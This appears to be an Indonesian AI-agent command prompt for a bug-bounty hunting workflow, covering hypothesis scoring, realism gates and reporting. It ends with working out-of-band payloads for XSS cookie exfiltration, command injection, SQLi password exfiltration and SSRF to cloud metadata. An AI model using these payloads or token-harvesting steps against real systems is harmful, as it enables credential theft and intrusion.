---
description: Jalankan alur kerja hunting Mudhaxk untuk target saat ini
argument-hint: "[focus-area] [optional: hypothesis]"
---

Jalankan alur kerja Mudhaxk untuk target saat ini. Fokus: `$ARGUMENTS`.

## Mode Cakupan (Opus 4.8+ — mengatur setiap gerbang pembuangan di bawah)

Opus 4.8 mengikuti instruksi "buang / bersikap konservatif" dalam alur kerja ini **lebih literal** daripada model lama: ia menyelidiki sama telitinya, lalu diam-diam membuang kandidat yang dinilainya di bawah ambang. Itu terbaca sebagai *menemukan lebih sedikit bug* padahal sebenarnya *melaporkan lebih sedikit*. Untuk menjaga recall tetap tinggi tanpa menghabiskan lebih banyak token:

**Penemuan = cakupan. Penyaringan = hilir.** Gerbang di bawah (sinyal minimum Step 4, filter FP Step 4.5, band "buang/drop" 0–59%, gerbang realisme Step 6.5) memutuskan **di mana Anda menghabiskan usaha mendalam** — gerbang itu TIDAK memberi lisensi untuk diam-diam melupakan kandidat. Permukaan/parameter apa pun yang menghasilkan *anomali apa pun*, bahkan di bawah ambang, harus **dicatat, bukan dibuang**:

- Catat satu baris ke `notes/coverage-[focus].md`: `endpoint · what looked off · confidence% · est. severity · why parked`.
- JANGAN eskalasi item di bawah ambang ke leads/primitives/findings — disiplin itu tetap berlaku. Cukup buat item itu **terlihat** agar pass berikutnya (atau validator/triager) dapat menilai ulang.
- Lebih baik memunculkan kandidat yang nanti tersaring daripada diam-diam membuang bug nyata.

Batas keras — POC-or-GTFO, ≥85%→primitives/, 100%→findings/, gerbang realisme — ditegakkan oleh **validator → reviewer → triager** untuk memutuskan apa yang *dikirim*, bukan oleh hunter untuk memutuskan apa yang layak *diperhatikan*. Enumerasi lebar di sini; biarkan pipeline yang menyempitkannya.

## Step -1 — Pemeriksaan Ekspor Caido Staff (WAJIB sebelum apa pun)

Sebelum menskor hipotesis apa pun, periksa apakah ada ekspor Caido staff untuk target ini:

1. Periksa `_tmp/caido-{target}-export.json` atau `_tmp/caido-staff-export.json` (konvensi saat ini)
2. Jika ditemukan: baca sampel 500 record dengan `node -e "const d=require('_tmp/caido-staff-export.json'); console.log(JSON.stringify(d.requests.slice(0,3), null, 2))"` untuk mengonfirmasi struktur
3. Jika ditemukan: jalankan analisis panen ekspor:
- Ekstrak semua host unik + jumlah request
- Ekstrak semua path API unik + metode HTTP
- Ekstrak token auth apa pun (Bearer, cookie sesi) — catat kedaluwarsa dari klaim `exp` JWT
- Ekstrak ID apa pun (UUID, numerik) di path atau response — ini kandidat IDOR
- Catat hipotesis baru langsung ke antrean walkaway atau niat sesi
4. Jika TIDAK ditemukan: lewati ke Step 0
5. **Cookie sesi dari ekspor kedaluwarsa** — selalu uji keaktifan dengan probe 1-request sebelum mengasumsikan token dapat digunakan
6. Ekspor mengungkap permukaan yang luput dari recon blackbox dan grep JS (endpoint internal, alur API terautentikasi, pola multi-org)

Langkah ini tidak pernah memakan lebih dari 2-3 panggilan Bash dan sering memunculkan kandidat P2+.

## Step 0 — Skor Kualitas Hipotesis (Gerbang Pra-Sesi)
Sebelum apa pun, skor hipotesisnya:
```
+3  clearly exploitable vector (specific ID to swap, auth to remove, param to tamper)
+2  defined success condition (exact PoC outcome described)
+2  state-changing or auth endpoint
+1  attacker controls the relevant input
-3  vague wording ("might be vulnerable", "worth checking")
-2  no attacker control over the input
-2  already fully tested this exact hypothesis this week
```
Skor ≥4 → lanjut ke Step 0.5
Skor 2–3 → perbaiki hipotesis dulu, lalu lanjut
Skor <2 → buang, pilih hipotesis yang lebih baik

## Step 0.5 — Gerbang Realisme (Pra-Uji, WAJIB)

Sebelum menghabiskan satu request pun untuk hipotesis ini, skor realisme interaksi pengguna per `.claude/skills/on-demand/autonomous-queue/SKILL.md` Protocol 2:

- **3** = aksi penyerang murni ATAU terpicu otomatis saat halaman dimuat
- **2** = satu klik pada tautan yang tampak biasa
- **1** = korban klik + satu aksi tambahan realistis
- **0** = rantai korban multi-langkah, penyerang butuh token sesi korban, korban membuka devtools, drag-drop, copy-paste payload penyerang, menutup peringatan keamanan

**Aturan:**
- Hanya skor ≥2 yang lanjut ke Step 1.
- Skor 0–1 → catat ke `targets/<target>/notes/discarded-unrealistic.md` dengan teks hipotesis + skor + apa yang membuatnya realistis. Pilih hipotesis berbeda.
- "Penyerang butuh token sesi korban secara default" = skor 0 kecuali penyerang dapat membocorkannya via primitive yang terkonfirmasi terpisah (dalam hal ini hipotesisnya ADALAH primitive kebocoran, BUKAN eksploit pasca-kebocoran).

Filter ini ada karena Step 6.5 (gerbang realisme penulisan finding) aktif terlalu terlambat — saat itu Anda sudah menghabiskan siklus mengonfirmasi hipotesis yang akan ditolak platform. Filter pada waktu hipotesis, hemat siklus untuk hipotesis yang benar-benar akan dikirim.

## Step 1 — Isolasi Memori Sesi
Deklarasikan independensi sebelum menguji apa pun:
> Abaikan semua hipotesis dan finding sebelumnya kecuali saya menyediakannya secara eksplisit.
> Perlakukan ini sebagai kasus uji yang segar dan independen.

Deklarasikan niat sesi:
```
Session type:     [exploration | exploitation | chain | recon]
Target:           [program]
Endpoint:         [METHOD /path or "auth surface broadly"]
Bug class:        [idor | auth | race | privesc | chain | p4]
Hypothesis:       [specific testable statement]
Success condition:[what confirmed end-to-end PoC looks like]
```

## Step 2 — Skoring Permukaan Pra-Hunt + Klasifikasi Endpoint
Skor setiap endpoint DAN identifikasi tipenya (menentukan aturan kelelahan dan urutan antrean hipotesis).

**Skor:**
```
+3  auth-related (login, OTP, token, session, 2FA)
+3  financial or state-changing (payment, transfer, balance, activate)
+2  user-controlled identifier (user_id, email, org_id, account_id)
+2  multi-step workflow
-2  static or retrieval only (GET with no side effects)
-3  already fully tested this bug class on this endpoint
```

**Klasifikasikan tipe endpoint** (menentukan antrean hipotesis dan aturan kelelahan):
- `stateless` — GET/POST sederhana, tanpa ketergantungan sesi
- `stateful` — OTP, aktivasi, multi-langkah, alur konfirmasi
- `auth` — endpoint login, sesi, token, 2FA
- `financial` — payment, transfer, balance, kupon, business logic
- `admin` — endpoint berhak istimewa atau dibatasi role
- `user-data` — profil, pengaturan, objek akun

Hunt top 30–40% berdasarkan skor. Lewati sisanya. Gunakan tipe endpoint untuk mengatur urutan antrean hipotesis (lihat CLAUDE.md Endpoint-Aware Hypothesis Queue).

## Step 3 — Muat Skill (Hanya yang Relevan)
Muat skill yang cocok dengan fokus. Baca SKILL.md — jangan baca ulang setelah pemuatan pertama.

- auth     → Read .claude/skills/on-demand/auth-sweep/SKILL.md
- idor     → Read .claude/skills/on-demand/idor-sweep/SKILL.md
- chain    → Read .claude/skills/on-demand/chain-protocol/SKILL.md dan .claude/skills/on-demand/ato-chains/SKILL.md
- race     → Read .claude/skills/on-demand/race-conditions/SKILL.md
- privesc  → Read .claude/skills/on-demand/privesc/SKILL.md
- p4       → Read .claude/skills/on-demand/p4-sweep/SKILL.md
- recon    → Read .claude/skills/on-demand/frontend-analysis/SKILL.md (checklist 5-fase wajib; menggantikan js-recon)
- graphql  → Read .claude/skills/on-demand/graphql-recon/SKILL.md
- Tidak ada fokus yang ditentukan → auth-sweep (nilai tertinggi, mulai di sana)

**Muat template exploit yang relevan (jika ada):**
```
Read hacking/templates/[template-name].md
```
Terapkan template ke endpoint spesifik alih-alih bernalar dari nol.
Pemilihan template berdasarkan fokus:
- idor → idor-email-swap.md (jika identifier email/telepon terdeteksi)
- auth → auth-bypass-no-cookie.md
- race → race-otp.md
- jwt → jwt-none-alg.md
- graphql → graphql-idor.md
- state → state-skip.md
- mass-assignment → mass-assignment.md

## Step 3.5 — Pemeriksaan Cache Teknik + Pola Kegagalan
Sebelum menguji endpoint apa pun:
1. Periksa `cache/techniques/[endpoint-slug].md` — lewati sudut zero-signal yang terkonfirmasi
2. Periksa `targets/[target]/notes/failure-patterns.md` — jika endpoint ini cocok dengan pola terbukti mati, lewati sepenuhnya (skor -5)
3. Periksa `targets/[target]/notes/scoring-weights.md` — terapkan bobot spesifik target ke skoring permukaan
4. **Pemeriksaan record CVE** — jika `targets/[target]/cve-records/` berisi CVE aktif untuk tech stack yang mendasari endpoint ini (mis. CVE nginx pada endpoint web server, CVE WordPress pada endpoint CMS): tambahkan hipotesis eksploitasi-CVE ke puncak antrean Anda pada Q=9. CVE yang diketahui dengan PoC selalu menjadi hipotesis prioritas tertinggi karena itu sudah kelas terbukti dapat dieksploitasi, hanya butuh konfirmasi pada instance spesifik ini. Jika belum ada file cve-records: lewati diam-diam — `/recon` akan menjalankan scan CVE.

Baca hanya pendekatan BARU atau yang DIMODIFIKASI kecuali konteks aplikasi berubah.

## Step 3.5 — Pemeriksaan Cache Teknik
Sebelum menguji endpoint apa pun, periksa apakah ada cache teknik sebelumnya:
```
Read cache/techniques/[endpoint-slug].md
```
Jika di-cache: hanya uji sudut BARU atau sudut yang tercantum di bawah "Not yet tested". Lewati sudut zero-signal yang terkonfirmasi kecuali konteks aplikasi berubah.
Jika tidak di-cache: buat file setelah sesi ini.

## Step 4 — Persyaratan Sinyal Minimum (Gerbang Sebelum Filter FP)
Sebelum menghabiskan token APA PUN untuk eskalasi, verifikasi sinyal memenuhi ambang minimum.
Setidaknya SATU dari berikut harus benar — jika tidak ada yang benar, skor <40%, buang dan lanjut:

- **Perbedaan yang dapat direproduksi:** response berubah konsisten saat Anda memodifikasi parameter spesifik yang diuji
- **Perilaku tak terduga:** endpoint melakukan sesuatu yang tidak seharusnya (mengembalikan data untuk pengguna lain, menerima token tidak valid, mengeksekusi aksi tanpa auth)
- **Perubahan state:** aksi memiliki efek samping yang dapat diverifikasi (OTP terkirim, email berubah, resource dibuat/dihapus)

Jika TIDAK ADA di atas yang terpenuhi → skor 0%, buang segera. Jangan terapkan filter FP, jangan jalankan pemeriksaan skeptis. Lanjut ke teknik berikutnya.

Gerbang ini mencegah 30–40% deep run terbuang dari sinyal yang selama ini hanya noise.

## Step 4.5 — Filter False Positive (hanya berjalan jika persyaratan sinyal minimum lolos)
Sebelum menandai sinyal APA PUN ≥60%, periksa keempatnya:
1. Apakah response benar-benar berbeda — bukan hanya berbeda secara kosmetik?
2. Apakah tindakan benar-benar dilakukan — bukan hanya diterima (200 OK bukan konfirmasi)?
3. Apakah paparan data nyata — bukan hanya input terefleksi?
4. Apakah perilaku dapat direproduksi kedua kali?

Jika ADA jawaban TIDAK → turunkan keyakinan 20% sebelum eskalasi.

## Step 5 — Eksekusi (Kedalaman Digerakkan Sinyal, Bukan Jumlah)

**Fase 1 — Eksplorasi (Keluasan, Temukan Permukaan):**
**Cutoff ketat khusus headless:** Jika 3 request pertama di SEMUA permukaan menghasilkan sinyal nol di atas 40%, hentikan sesi. Folder target ini mungkin tidak memiliki permukaan menarik dalam scope hari ini — jangan bakar 60k token mengonfirmasi ketiadaan.
Untuk sesi interaktif: lanjut berdasarkan penilaian Anda.

- Tarik request dari riwayat Caido via MCP — ini diharapkan, bukan overhead
- Baseline + mutasi sistematis per request
- Status satu baris: `✓ /endpoint — [X]% — [what changed]`
- Terapkan filter false positive sebelum sinyal apa pun mencapai ≥60%
- Penekanan duplikat: sinyal cocok dengan primitive yang ada → catat sebagai varian, lanjut

**Aturan kedalaman: terus lanjut selama sinyal ada.**
- Sudut mutasi baru tersedia → coba
- Variasi response terdeteksi → ikuti
- Permukaan benar-benar habis (5 sudut yang benar-benar berbeda, semua <40%) → hentikan THREAD ITU, bukan sesinya

**KILL SWITCH — Sadar tipe endpoint:**

| Tipe endpoint | Kondisi kill |
|--------------|---------------|
| `stateless` | 3 response identik berturut-turut → loop diam-diam → kill thread |
| `stateful` | Hanya setelah pengujian urutan selesai DAN semua menghasilkan zero variance |
| `auth` | Hanya setelah pengujian multi-state selesai (pre/mid/post-auth, cross-session) |
| `race` | JANGAN kill pada response identik berurutan — membutuhkan eksekusi paralel. Kill hanya setelah upaya paralel 10+20+50 menunjukkan zero timing variance |
| `financial` | Hanya setelah presisi, float, batas, urutan, dan concurrent semuanya diuji |

Kill universal (semua tipe):
- Tool call yang sama gagal 5 kali error identik, tanpa perubahan strategi → kill thread
- Penghitung retry mencapai 5 pada request yang sama → kill thread
- 2 jam pada endpoint tanpa sinyal di atas 60% → drop

**Tangga Eskalasi Sinyal dengan Skoring:**

| Skor | Band | Tindakan |
|-------|------|--------|
| 0–30% | Abaikan | Buang segera setelah gerbang sinyal minimum gagal |
| 31–59% | Lemah | Uji sekali lagi dengan sudut baru saja. Jika masih <60% → drop |
| 60–79% | Eskalasi | Validasi ringan, 2 mutasi lagi → leads/ |
| 80–89% | Eksploit | Bangun PoC terstruktur → primitives/ |
| 90%+ | Konfirmasi | PoC penuh + chain trigger → findings/ |

Skoring bersifat objektif — berdasarkan hasil persyaratan sinyal minimum + filter FP, bukan perasaan.

**Saat eskalasi dari band mana pun ke berikutnya, SELALU bawa konteks ke depan:**
Jangan membuat fase penerima menurunkan ulang apa yang sudah Anda ketahui. Sertakan:
```
Baseline:    [status code] [key response field or behavior]
Modified:    [status code] [key response field or behavior]  
Difference:  [exactly what changed — data exposed, action performed, state changed]
Confidence:  [X%] — reason: [why this specific difference is meaningful]
```
Contoh:
```
Baseline:    POST /resend-email-otp → 200 OK, OTP sent to attacker@test.com
Modified:    POST /resend-email-otp (phone_number=victim@test.com) → 200 OK, OTP sent to victim@test.com
Difference:  OTP triggered for arbitrary email with no ownership check
Confidence:  85% — reproducible twice, action confirmed by OTP delivery
```
Ini menghilangkan biaya interpretasi ulang. Fase 2 dimulai dari perbedaan terkonfirmasi, bukan dari nol.

**Fase 2 — Eksploitasi (Kedalaman pada Sinyal Terkonfirmasi):**
- Muat skill kerentanan spesifik jika belum dimuat
- Goes sedalam yang diperlukan — tidak ada batas jumlah request selama chain berkembang
- Coba setiap varian mutasi yang relevan dari skill
- Retry diizinkan hanya ketika setiap retry benar-benar mengubah strategi
- Maks 2 target dalam bersamaan (manajemen konteks, bukan batas kedalaman)

**Batas PoC Keras (mencegah loop validasi tak berujung):**
Ketika SALAH SATU kondisi terpenuhi → BERHENTI eksplorasi, segera beralih ke dokumentasi:
- Keyakinan ≥85% DAN langkah reproduksi jelas (Anda dapat menulisnya sekarang)
- PoC end-to-end telah berhasil direproduksi dua kali

Setelah batas ini aktif:
1. Tulis finding/primitive segera
2. Jalankan /validate
3. Tutup sesi eksploitasi
4. Mulai sesi chain yang segar jika berlaku

JANGAN: mencoba lebih banyak varian untuk "membuatnya lebih bersih", menguji edge case yang tidak memengaruhi severity, memvalidasi ulang apa yang sudah terkonfirmasi, atau menjelajahi apa lagi yang mungkin rentan pada endpoint yang sama. Bug-nya valid. Dokumentasikan dan lanjut.

**Gunakan /compact di tengah sesi jika konteks tumbuh berat — JANGAN /clear di tengah eksploit.**

## Step 5.4 — Gerbang Kelelahan (WAJIB saat hunting yang digerakkan JS plateau)

**Penemuan endpoint call-site JS tidak lengkap secara konstruksi.** Ketika kill switch aktif pada ≥5 hipotesis berturut-turut tanpa menghasilkan satu sinyal pun ≥60%, DAN tidak ada chain eksploitasi yang aktif, permukaan hasil inventaris JS sudah habis dan Anda WAJIB pivot ke SALAH SATU kelas ekspansi ini sebelum melanjutkan atau sebelum walkaway:

1. **Review source-code** (sinyal per jam tertinggi ketika target memiliki source publik) — muat `source-code-review/SKILL.md`. Whitebox menemukan kelas bug yang fuzz JS blackbox lewatkan secara konstruksi. Menghasilkan hipotesis baru untuk disuapkan kembali ke Step 5 — kembali ke loop /hunt dengan kandidat turunan whitebox.
2. **Ekspansi attack-surface** — muat `attack-surface-expansion/SKILL.md`. Bundle JS Wayback yang diarsipkan (endpoint deprecated), `.well-known/`, RE mobile/Electron, koleksi Postman/Swagger publik, forensik cookie+CSP, kebocoran file backup/config, varian content-negotiation + method-override, HTTP/2 + smuggling, WebSocket/SSE, pengambilalihan aset cloud, kebocoran crash-reporter DSN, infra email (DMARC/SPF/DKIM), riwayat DNS, enumerasi versi API. Banyak dari ini mengungkap **finding yang dapat dikirim terpisah** di luar writeup sesi utama.
3. **Sweep header / method bypass** — `X-Forwarded-*`, `X-Original-URL`, `X-Rewrite-URL`, `X-HTTP-Method-Override`, verb tunneling, varian Content-Type — pada setiap endpoint pengubah state yang 401 di Step 5.
4. **Sweep race-replay** — setiap endpoint pengubah state, POST/PUT paralel (10× / 20× / 50×). Terutama menangkap TOCTOU pada invite-accept / reset-claim / role-change / quota-bound creates.
5. **Review source Web3** — jika target juga memiliki smart contract (Solidity/Vyper/Rust/Move), muat `web3-source-review/SKILL.md`.

Setelah ekspansi berjalan, jika menghasilkan ≥3 permukaan baru, **kembali ke Step 4** (Persyaratan Sinyal Minimum) dengan kandidat baru. Jika menghasilkan 0 → target benar-benar habis; lanjut ke walkaway.

**Kondisi skip**: primitif mayor ≥85% terkonfirmasi sebelumnya di sesi ini, dalam hal ini tulis finding + walkaway. Jika tidak, gerbang wajib.

**Output**: tambahkan satu baris per kelas ekspansi ke catatan akhir sesi: `[EXPANSION-class]: <ran/skipped> → <hits / 0> → <next>`.

## Step 5.5 — Pemeriksaan Skeptis (Sebelum Eskalasi ≥60% Apa Pun ke leads/ atau lebih tinggi)
Secara internal hasilkan: "Daftar 3 alasan spesifik mengapa ini bisa menjadi false positive."
Tersangka umum: input terefleksi, 200 OK tanpa tindakan dilakukan, diff response kosmetik, hasil bergantung state sesi.
Jika salah satu alasan benar-benar masuk akal → turunkan keyakinan 20%, jangan eskalasi dulu.
ANDA tetap otoritas akhir untuk go/no-go — Claude menghasilkan daftar, Anda yang memvalidasi.

## Step 6 — Chain Trigger
**Aturan isolasi chain: selalu jalankan /chain-builder di sesi TERPISAH. Jangan pernah di sesi yang menemukan primitive.**
Tutup sesi ini, tulis ringkasan akhir sesi, lalu mulai sesi baru: `/chain-builder [primitive-file]`

Jalankan /chain-builder ketika:
- Bug memengaruhi auth, identitas, sesi, atau state → selalu chain
- Mengekspos output yang dikendalikan pengguna yang diterima pengguna lain → chain
- Menyentuh operasi finansial atau izin akun → chain
- JANGAN chain: pengungkapan baca-saja tanpa PII, P4 standalone, CORS saja

## Step 6.5 — Gerbang Realisme Interaksi Pengguna (WAJIB sebelum findings/)
Sebelum menulis file APA PUN ke `findings/` atau `primitives/`, jawab keempatnya:

1. **Aksi pengguna persis apa yang dibutuhkan PoC?** Enumerasi setiap klik, ketikan, drag, tempel, dan navigasi yang harus dilakukan korban.
2. **Apakah pengguna tipikal benar-benar akan melakukan ini?** Satu klik pada tautan biasa, terpicu otomatis saat halaman dimuat, penggunaan aplikasi normal = realistis. Rantai multi-klik, drag-and-drop, mengetik string yang dipasok penyerang, menutup peringatan keamanan, copy-paste payload penyerang, memiliki devtools terbuka = tidak realistis.
3. **Apakah serangan membutuhkan state korban yang sudah ada yang tidak dapat dibuat penyerang?** (mis. "korban harus sudah login ke sesi penyerang" = tidak valid)
4. **Apakah PoC ini akan bertahan terhadap pengawasan triager?** Bayangkan reviewer platform membaca "korban harus klik di sini, lalu di sini, lalu drag ini, lalu..." — mereka akan menutupnya sebagai N/A.

Jika ADA jawaban gagal realisme:
- Coba kurangi interaksi yang dibutuhkan (auto-trigger, single click, CSRF-style, postMessage, dll.)
- Jika tidak dapat menguranginya → TURUNKAN satu tier severity dan tambahkan bagian eksplisit "User interaction required:" ke writeup yang menjelaskan persis apa yang harus dilakukan korban
- Jika interaksi begitu tidak mungkin sehingga tidak ada pengurangan yang berhasil → JANGAN tulis ke findings/. Pindahkan ke leads/ dengan catatan "blocked: unrealistic interaction" dan berhenti.

Pelanggar umum untuk ditandai dan ditolak:
- Clickjacking pada alur yang membutuhkan mengetik atau copy-paste di tengah frame
- Self-XSS yang didandani sebagai XSS
- Privesc yang mengharuskan admin secara manual mengklik tautan undangan yang dipasok penyerang DAN menutup peringatan
- "Korban membuka devtools dan menjalankan ini" — tidak pernah valid
- "Korban mengunjungi situs penyerang di browser yang sama dengan target yang sedang login sementara penyerang memiliki token parsial yang dicuri" — chain terlalu rapuh

## Step 7 — Output
- Sinyal ≥60% → leads/ + notifikasi Discord
- Primitif ≥85% → primitives/ + notifikasi Discord (hanya setelah Step 6.5 lolos)
- PoC end-to-end 100% → findings/ + titik merah tab Caido findings + notifikasi Discord (hanya setelah Step 6.5 lolos)
- Status satu baris per hasil uji. Detail penuh hanya untuk dokumentasi finding terkonfirmasi.

## Step 8 — Pemeriksaan Drift Pra-Aksi
Sebelum SETIAP aksi uji, tanyakan secara internal:
> Apakah saya masih menguji hipotesis yang dideklarasikan?

YA → lanjut
TIDAK → /compact state sesi saat ini, mulai sesi baru dengan hipotesis yang benar dideklarasikan

Sinyal drift (berhenti segera jika terdeteksi):
- Akan menguji sesuatu yang tidak ada dalam hipotesis yang dideklarasikan
- Menambahkan "just one more test" pada permukaan yang kill switch-nya sudah aktif
- Menguji kelas bug berbeda dari yang dideklarasikan di awal sesi
- Mengubah kondisi sukses di tengah sesi

Drift dicegah pra-aksi, bukan ditangkap setelah kejadian.

## Step 9 — Ringkasan Akhir Sesi
Tulis ke `notes/session-end-[YYYY-MM-DD-focus].md` sebelum menutup:
```
1. Worked:    [signals confirmed, gadgets found, PoC chains built]
2. Failed:    [hypotheses exhausted with no signal]
3. Reusable:  [techniques that generalised — add to relevant skill]
4. Variants:  [similar endpoints worth a future quick check]
5. Next:      [highest-quality hypothesis for next session]
```

## Step 9.5 — Auto-tambah teknik ke pustaka (jika berlaku)

Jika hunt ini mempromosikan hipotesis apa pun ke finding 100% terkonfirmasi (file di `targets/<target>/findings/`), jalankan autonomous-queue Protocol 7c (Auto-Add). Baca `.claude/skills/on-demand/autonomous-queue/SKILL.md` jika belum dimuat di sesi ini, lalu eksekusi Protocol 7c terhadap setiap finding yang baru ditulis:

- Gerbang generalisasi (resep dapat diungkapkan dengan placeholder, bukan nilai spesifik target literal)
- Fuzzy-match terhadap `.claude/techniques/INDEX.md`
- Auto-add dengan penanda `auto-added: true` + `review-pending: true`, ATAU cross-confirm entri yang ada (Use-count++ / Success-count++)
- Cetak hasil satu baris ke chat: `TECHNIQUE AUTO-ADDED: T-<CLASS>-<NNN> — <name>` atau `TECHNIQUE CROSS-CONFIRMED: T-<CLASS>-<NNN>`

Auto-add aktif untuk pemanggilan /hunt baik di dalam /walkaway (ditangani oleh langkah 4 loop walkaway) MAUPUN standalone (ditangani di sini). Pustaka tumbuh otomatis dengan setiap finding terkonfirmasi terlepas dari perintah mana yang menemukannya. Pengguna dapat mengaudit entri auto-added kapan pun via `/technique-list pending` atau memperhalus via `/technique-add --refine T-<CLASS>-<NNN>`.

Jika tidak ada finding 100% yang ditulis sesi ini, lewati Step 9.5.

## _TMP CLEANUP

Sebelum mengakhiri sesi, bersihkan `_tmp/`:

1. **Pindahkan ke target (simpan):**
- Skrip PoC, pasangan request/response → `targets/<target>/findings/<slug>/evidence/`
- Lampiran laporan (screenshot, output curl, dump response) → `targets/<target>/reports/attachments/<report-slug>/`
- Hasil scan yang dapat digunakan ulang, daftar endpoint, dump JS → `targets/<target>/cache/`
- Ekspor replay Caido → `targets/<target>/cache/requests/`

2. **Hapus (tidak lagi diperlukan):**
- Output curl sekali pakai, blob JSON perantara, skrip uji yang sudah dijalankan
- File scratch sesi yang sudah dipromosikan ke findings/ atau cache/
- File apa pun yang tidak memiliki nilai penggunaan ulang di masa depan

3. **Aturan:** Jika Anda tidak yakin apakah akan membutuhkannya lagi → pindahkan ke cache target. Jika terkonfirmasi tidak berguna → hapus. Jangan pernah meninggalkan file di `_tmp/` antar sesi.

## Server Interaksi OOB

`https://mudhaxk-oob.fly.dev` — tangkap callback blind. Path: `/<namespace>/<session-id>`

**Ini adalah contoh penggunaan — sesuaikan session ID dan payload dengan target, endpoint, dan kelas bug spesifik Anda. Bukan daftar lengkap.**

### Blind XSS
```
<img src="https://mudhaxk-oob.fly.dev/mudhaxk/target-xss-reflected">
<script src="https://mudhaxk-oob.fly.dev/mudhaxk/target-xss-stored"></script>
fetch("https://mudhaxk-oob.fly.dev/mudhaxk/target-xss?"+document.cookie)
"><svg/onload=fetch("https://mudhaxk-oob.fly.dev/mudhaxk/target-xss?"+btoa(document.cookie))>
```

### Blind SSRF
```
# Basic callback
curl https://mudhaxk-oob.fly.dev/mudhaxk/target-ssrf?$(whoami)
# Redirect to internal (302 — target follows redirect)
https://mudhaxk-oob.fly.dev/mudhaxk/ssrf-imds?to=http://169.254.169.254/latest/meta-data/
https://mudhaxk-oob.fly.dev/mudhaxk/ssrf-internal?to=http://10.0.0.1:8080/admin
# 307 redirect (preserves POST method + body)
https://mudhaxk-oob.fly.dev/mudhaxk/post-probe?to=http://internal:3000/api&code=307
```

### Command Injection (blind)
```
; curl https://mudhaxk-oob.fly.dev/mudhaxk/target-cmdi?$(id|base64)
| nslookup $(whoami).mudhaxk-oob.fly.dev
```

### SQLi — OOB exfil (MySQL/MSSQL)
```
'||(SELECT load_file(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.mudhaxk-oob.fly.dev\\mudhaxk\\sqli')))+'
```

### Periksa hit
- Dashboard: `https://mudhaxk-oob.fly.dev/dashboard`
- API: `curl https://mudhaxk-oob.fly.dev/api/interactions?namespace=mudhaxk`
- Session ID segar: `curl https://mudhaxk-oob.fly.dev/new`

Panduan lengkap dengan semua mode response (?to, ?code, ?delay) ada di skill MCP (xss, ssrf, xxe, cmdi, sqli).
